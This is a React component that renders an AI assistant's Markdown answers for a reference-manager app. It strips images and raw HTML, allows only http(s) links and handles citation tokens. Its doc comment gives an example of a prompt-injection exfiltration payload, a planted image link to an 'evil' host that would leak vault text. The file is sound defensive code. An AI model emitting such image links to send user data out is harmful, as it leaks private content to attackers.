import type { ReactNode } from 'react';
import ReactMarkdown, { defaultUrlTransform } from 'react-markdown';
import remarkGfm from 'remark-gfm';
import { getValidHttpUrl } from '@/lib/safeUrl';

const CITATION = /\[\[item:([0-9a-zA-Z-]+)(?:\|([^\]]{1,40}))?\]\]/g;
const CITE_SCHEME = 'bibbi-item:';

/**
 * bibbi's answer as Markdown (refhub-io/refhub.io#447), made safe for text a model wrote after
 * reading paper notes and abstracts other tools put in front of it:
 * - no raw HTML, and no images: an image renders as its alt text, so a planted
 *   ![](https://evil/?q=…) can't send vault text anywhere;
 * - links only for http(s) URLs, opened on click, with noopener noreferrer nofollow;
 * - [[item:<id>]] citations go to renderCitation.
 */
export function BibbiMarkdown({ text, renderCitation }: {
  text: string;
  renderCitation: (itemId: string, where?: string) => ReactNode;
}) {
  const withCitations = text.replace(CITATION, (_m, id: string, where?: string) => `[cite](${CITE_SCHEME}${id}${where ? `?${encodeURIComponent(where)}` : ''})`);
  return (
    <div className="prose prose-sm max-w-none dark:prose-invert prose-p:my-2 prose-ul:my-2 prose-ol:my-2 prose-pre:my-2">
      <ReactMarkdown
        remarkPlugins={[remarkGfm]}
        urlTransform={(url) => (url.startsWith(CITE_SCHEME) ? url : defaultUrlTransform(url))}
        components={{
          img: ({ alt }) => <span className="text-muted-foreground">[{alt || 'image'}]</span>,
          a: ({ href, children }) => {
            if (href?.startsWith(CITE_SCHEME)) {
              const [id, where] = href.slice(CITE_SCHEME.length).split('?');
              return <>{renderCitation(id, where ? decodeURIComponent(where) : undefined)}</>;
            }
            const safe = getValidHttpUrl(href);
            if (!safe) return <span>{children}</span>;
            return <a href={safe} target="_blank" rel="noopener noreferrer nofollow">{children}</a>;
          },
        }}
      >
        {withCitations}
      </ReactMarkdown>
    </div>
  );
}
